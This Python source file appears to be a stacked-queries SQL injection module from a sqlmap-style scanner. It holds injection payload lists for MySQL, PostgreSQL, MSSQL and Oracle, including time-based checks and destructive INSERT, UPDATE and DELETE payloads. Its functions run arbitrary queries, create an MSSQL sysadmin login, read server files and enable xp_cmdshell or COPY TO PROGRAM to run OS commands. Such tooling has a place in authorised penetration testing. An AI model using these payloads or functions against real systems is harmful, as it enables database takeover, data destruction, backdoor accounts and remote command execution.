"""Stacked queries SQL injection technique."""

from typing import Dict, List, Optional, Generator
from .base import BaseTechnique, TechniqueResult
from ..core.injector import InjectionPoint


class StackedQueries(BaseTechnique):
    """Stacked queries SQL injection detection and exploitation."""

    name = "Stacked queries"
    risk_level = 2  # Higher risk - can execute arbitrary queries

    # Basic stacked query payloads
    BASIC_PAYLOADS = [
        "'; SELECT 1-- -",
        '"; SELECT 1-- -',
        "; SELECT 1-- -",
        "'); SELECT 1-- -",
        "')); SELECT 1-- -",
    ]

    # Time-based stacked query payloads for detection
    TIME_PAYLOADS = {
        'mysql': [
            "'; SELECT SLEEP({delay})-- -",
            "'; DO SLEEP({delay})-- -",
        ],
        'postgresql': [
            "'; SELECT pg_sleep({delay})-- -",
            "'; SELECT pg_sleep({delay});-- -",
        ],
        'mssql': [
            "'; WAITFOR DELAY '0:0:{delay}'-- -",
            "'; EXEC master..xp_cmdshell('ping -n {delay} 127.0.0.1')-- -",
        ],
        'oracle': [
            "'; BEGIN DBMS_LOCK.SLEEP({delay}); END;-- -",
        ],
    }

    # Dangerous payloads (only with high risk level)
    DANGEROUS_PAYLOADS = {
        'mysql': [
            "'; INSERT INTO {table} VALUES({values})-- -",
            "'; UPDATE {table} SET {column}={value}-- -",
            "'; DELETE FROM {table} WHERE {condition}-- -",
        ],
        'mssql': [
            "'; EXEC sp_configure 'show advanced options', 1-- -",
            "'; EXEC xp_cmdshell '{command}'-- -",
        ],
    }

    DEFAULT_DELAY = 5

    def __init__(self, *args, delay: int = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.delay = delay or self.DEFAULT_DELAY

    def get_payloads(self) -> Generator[str, None, None]:
        """Generate stacked query payloads."""
        for payload in self.BASIC_PAYLOADS:
            yield payload

    def test(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """Test for stacked queries injection using time-based confirmation."""
        for dbms, payloads in self.TIME_PAYLOADS.items():
            if self.target_dbms and self.target_dbms != dbms:
                continue

            for payload_template in payloads:
                payload = payload_template.format(delay=self.delay)
                result = self._test_payload(point, payload, dbms)
                if result and result.vulnerable:
                    return result

        return None

    def _test_payload(self, point: InjectionPoint, payload: str,
                      dbms: str) -> Optional[TechniqueResult]:
        """Test a single stacked query payload using timing."""
        resp, response_time = self.make_request(point, payload)

        if resp is None:
            return None

        # Check if delay was observed
        threshold = self.delay * 0.8
        if response_time >= threshold:
            # Confirm with second request
            resp2, response_time2 = self.make_request(point, payload)

            if response_time2 >= threshold:
                return TechniqueResult(
                    vulnerable=True,
                    payload=payload,
                    confidence=0.8,
                    dbms=dbms,
                    details={
                        'delay': self.delay,
                        'response_time': response_time,
                        'confirmed': True,
                    }
                )

        return None

    def execute_query(self, point: InjectionPoint, query: str) -> bool:
        """
        Execute arbitrary query using stacked queries.

        WARNING: This can be destructive. Use with extreme caution.
        Returns True if query execution was successful (no error).
        """
        if self.risk_level < 2:
            return False

        payload = f"'; {query}-- -"
        resp, _ = self.make_request(point, payload)

        if resp:
            has_error, _ = self.response_analyzer.detect_sql_error(resp.text)
            return not has_error

        return False

    def create_user(self, point: InjectionPoint, username: str,
                    password: str, dbms: str = None) -> bool:
        """Attempt to create database user (MSSQL specific)."""
        if self.risk_level < 3:
            return False

        dbms = dbms or self.target_dbms

        if dbms == 'mssql':
            queries = [
                f"CREATE LOGIN {username} WITH PASSWORD='{password}'",
                f"sp_addsrvrolemember '{username}', 'sysadmin'",
            ]
            for query in queries:
                self.execute_query(point, query)
            return True

        return False

    def read_file(self, point: InjectionPoint, filepath: str,
                  dbms: str = None) -> Optional[str]:
        """
        Attempt to read file using stacked queries.

        This requires specific permissions and is DBMS dependent.
        """
        dbms = dbms or self.target_dbms

        if dbms == 'mysql':
            # MySQL LOAD_FILE (requires FILE privilege)
            query = f"SELECT LOAD_FILE('{filepath}')"
            # Would need to combine with another extraction technique
            return None

        elif dbms == 'mssql':
            # MSSQL bulk insert or xp_cmdshell
            query = f"EXEC xp_cmdshell 'type {filepath}'"
            # Would need to combine with another extraction technique
            return None

        return None

    def execute_command(self, point: InjectionPoint, command: str,
                        dbms: str = None) -> bool:
        """
        Attempt OS command execution using stacked queries.

        WARNING: This is extremely dangerous and only works in specific configurations.
        """
        if self.risk_level < 3:
            return False

        dbms = dbms or self.target_dbms

        if dbms == 'mssql':
            # xp_cmdshell (requires sysadmin role or explicit permission)
            queries = [
                "EXEC sp_configure 'show advanced options', 1",
                "RECONFIGURE",
                "EXEC sp_configure 'xp_cmdshell', 1",
                "RECONFIGURE",
                f"EXEC xp_cmdshell '{command}'",
            ]
            for query in queries:
                self.execute_query(point, query)
            return True

        elif dbms == 'postgresql':
            # PostgreSQL COPY TO/FROM (requires superuser)
            query = f"COPY (SELECT '') TO PROGRAM '{command}'"
            return self.execute_query(point, query)

        return False
